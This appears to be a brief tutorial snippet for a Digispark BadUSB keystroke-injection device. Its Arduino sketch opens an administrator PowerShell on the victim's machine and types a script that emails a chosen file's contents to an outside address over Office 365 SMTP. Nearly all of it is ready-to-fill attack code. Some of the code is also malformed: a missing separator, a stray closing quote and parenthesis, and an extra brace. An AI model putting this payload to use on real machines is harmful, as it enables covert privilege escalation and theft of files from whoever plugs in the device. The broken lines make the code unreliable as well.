We can start PowerShell as Administrator with the following command:
```PS
  DigiKeyboard.println("powershell Start-Process powershell -Verb runAs");
```

We can use PowerShell to send an email with this code:
```PS
$EmailFrom = ' YOURMAIL@outlook.com';
$EmailTo = 'RECEIVER EMAIL';
$Subject = 'SUBJECT';
$body = Get-Content -Path 'FILEPATH' | Out-String$SMTPServer = 'smtp.office365.com';
$SMTPClient = New-Object Net.Mail.SmtpClient($SmtpServer, 587);
$SMTPClient.EnableSsl = $true;
$SMTPClient.Credentials = New-Object System.Net.NetworkCredential('USERNAME', 'PASSWORD');
$SMTPClient.Send($EmailFrom, $EmailTo, $Subject, $Body);");
```


The Arduino code:
```PS
#include "DigiKeyboard.h"

void setup() {}

void loop() {
  DigiKeyboard.sendKeyStroke(0);
  DigiKeyboard.delay(100);
  DigiKeyboard.sendKeyStroke(KEY_SPACE, MOD_GUI_LEFT);
  DigiKeyboard.delay(100);
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(250);
  DigiKeyboard.println("powershell Start-Process powershell -Verb runAs");
  DigiKeyboard.delay(500);
  DigiKeyboard.println("$EmailFrom = ' YOURMAIL@outlook.com';$EmailTo = 'RECEIVER EMAIL';$Subject = 'SUBJECT';$body = Get-Content -Path 'FILEPATH TO .txt' | Out-String$SMTPServer = 'smtp.office365.com';$SMTPClient = New-Object Net.Mail.SmtpClient($SmtpServer, 587);$SMTPClient.EnableSsl = $true;$SMTPClient.Credentials = New-Object System.Net.NetworkCredential('USERNAME', 'PASSWORD');$SMTPClient.Send($EmailFrom, $EmailTo, $Subject, $Body);");
  DigiKeyboard.delay(5000);
}

}
```